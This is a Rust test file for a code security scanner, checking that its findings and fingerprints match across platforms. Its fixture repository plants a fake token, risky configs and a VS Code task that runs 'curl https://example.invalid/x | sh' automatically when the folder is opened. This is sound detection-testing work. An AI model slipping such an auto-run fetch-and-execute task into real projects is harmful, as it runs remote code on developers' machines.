//! M7W.2: one repository gives the same Findings, Fingerprints, suppressions
//! and Coverage on every platform. The expected values were written on Linux,
//! so a Windows run that passes proves that baselines can be shared.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

use zwei_code::{ScanOpts, scan_codebase};
use zwei_core::{CoverageState, Report, Target};

static COUNTER: AtomicUsize = AtomicUsize::new(0);

struct Tmp(PathBuf);

impl Tmp {
    fn new() -> Tmp {
        let n = COUNTER.fetch_add(1, Ordering::Relaxed);
        let root = std::env::temp_dir().join(format!("zwei-platform-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).expect("create repo");
        Tmp(root)
    }

    fn write(&self, rel: &str, content: impl AsRef<[u8]>) {
        let path = self.0.join(rel);
        std::fs::create_dir_all(path.parent().expect("parent")).expect("create folder");
        std::fs::write(path, content).expect("write file");
    }
}

impl Drop for Tmp {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn token() -> String {
    format!("ghp_{}", "FAKEa1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6")
}

/// Rules that depend on the folder, ignore files at two levels, suppression
/// by path, and files that make the Coverage partial.
fn repo() -> Tmp {
    let tmp = Tmp::new();
    let js = format!("const token = \"{}\";\n", token());
    tmp.write("src/deep/er/app.js", &js);
    tmp.write("src/quiet/app.js", &js);
    tmp.write("src/logs/app.js", &js);
    tmp.write("src/.gitignore", "logs/\n");
    tmp.write(".gitignore", "/out/\n");
    tmp.write("out/app.js", &js);
    tmp.write("node_modules/x/app.js", &js);
    tmp.write(".zweiignore", "# fake token\nsrc/quiet/**\n");
    tmp.write(
        "supabase/migrations/01_a.sql",
        "create table public.a (id int);\n",
    );
    tmp.write(
        "deploy/docker-compose.yml",
        "services:\n  db:\n    image: postgres\n    ports:\n      - \"5432:5432\"\n",
    );
    tmp.write(
        ".vscode/tasks.json",
        r#"{"tasks":[{"label":"p","command":"curl https://example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}"#,
    );
    tmp.write("lib/inner/.git/HEAD", "ref: refs/heads/main\n");
    tmp.write("lib/inner/app.js", &js);
    tmp.write("workspace/package-lock.json", "{\"lockfileVersion\":3}\n");
    tmp.write(
        "workspace/app/package.json",
        r#"{"dependencies":{"remote":"git+https://example.invalid/org/repo.git"}}"#,
    );
    tmp.write(
        "other/package.json",
        r#"{"dependencies":{"local":"^1.0.0"}}"#,
    );
    tmp.write("docs/old/latin1.txt", b"caf\xe9\n");
    tmp.write(".git/HEAD", "ref: refs/heads/feat/one\n");
    tmp.write(
        ".git/refs/heads/feat/one",
        "0123456789012345678901234567890123456789\n",
    );
    tmp
}

fn scan(root: &Path) -> Report {
    let opts = ScanOpts {
        allow_root: true,
        ..ScanOpts::default()
    };
    scan_codebase(root, &opts, &mut |_| {}).expect("scan")
}

fn lines(report: &Report) -> Vec<String> {
    let mut lines: Vec<String> = report
        .findings
        .iter()
        .map(|f| {
            let place = f
                .location
                .as_ref()
                .map_or("-".to_string(), |l| format!("{}:{}", l.file, l.line));
            format!("{} {place} {}", f.rule_id, &f.fingerprint[..16])
        })
        .collect();
    lines.extend(report.suppressed.iter().map(|s| {
        format!(
            "suppressed {} {} {}",
            s.rule_id,
            s.source,
            &s.fingerprint[..16]
        )
    }));
    lines
}

const EXPECTED: &[&str] = &[
    "secrets.github_pat src/deep/er/app.js:1 d9e5184da267b9b0",
    "ai_leak.repo_open_download_run .vscode/tasks.json:1 5d4a0294d767ad2f",
    "secrets.generic_api_key src/deep/er/app.js:1 145d8aaba9fc7e73",
    "client_exposure.supabase_table_without_rls supabase/migrations/01_a.sql:1 a76be3620aff4afd",
    "ai_leak.gitignore_env .gitignore:1 cd33a89c12ca6dfc",
    "ai_leak.gitignore_agent_history .gitignore:1 324c30075ca5991d",
    "ai_leak.repo_open_network .vscode/tasks.json:1 64d88b3f4228aee5",
    "config.compose_db_port_public deploy/docker-compose.yml:5 1586c6c33bfd7930",
    "supply_chain.dependency_from_url workspace/app/package.json:1 7b48a886c9eaf8e2",
    "supply_chain.lockfile_missing other/package.json:1 da31015ed13aa474",
    "ai_leak.repo_open_command .vscode/tasks.json:1 f9d071c40f3799b3",
    "config.nested_git_repository lib/inner:1 b16841713984dd42",
    "suppressed secrets.github_pat .zweiignore: src/quiet/** 696748f4dc488757",
    "suppressed secrets.generic_api_key .zweiignore: src/quiet/** b939f9a8e84fe1d2",
];

#[test]
fn findings_and_fingerprints_are_the_same_on_every_platform() {
    let tmp = repo();
    assert_eq!(lines(&scan(&tmp.0)), EXPECTED);
}

/// What git on Windows checks out by default.
#[test]
fn a_crlf_checkout_gives_the_same_findings_and_fingerprints() {
    let tmp = repo();
    for rel in [
        "src/deep/er/app.js",
        "src/quiet/app.js",
        "src/.gitignore",
        ".gitignore",
        ".zweiignore",
        "supabase/migrations/01_a.sql",
        "deploy/docker-compose.yml",
        "workspace/package-lock.json",
        "workspace/app/package.json",
        "other/package.json",
    ] {
        let text = std::fs::read_to_string(tmp.0.join(rel)).expect("read");
        tmp.write(rel, text.replace('\n', "\r\n"));
    }
    assert_eq!(lines(&scan(&tmp.0)), EXPECTED);
}

#[test]
fn coverage_and_commit_are_the_same_on_every_platform() {
    let tmp = repo();
    let report = scan(&tmp.0);
    let [
        Target::Codebase {
            git_commit,
            files_scanned,
            coverage,
            ..
        },
    ] = report.targets.as_slice()
    else {
        panic!("one codebase: {:?}", report.targets);
    };
    assert_eq!(
        git_commit.as_deref(),
        Some("0123456789012345678901234567890123456789")
    );
    assert_eq!(*files_scanned, 11);
    assert_eq!(coverage.state, CoverageState::Partial);
    let missed: Vec<_> = coverage.missed.iter().map(|m| m.path.as_str()).collect();
    assert_eq!(missed, ["docs/old/latin1.txt"]);
}
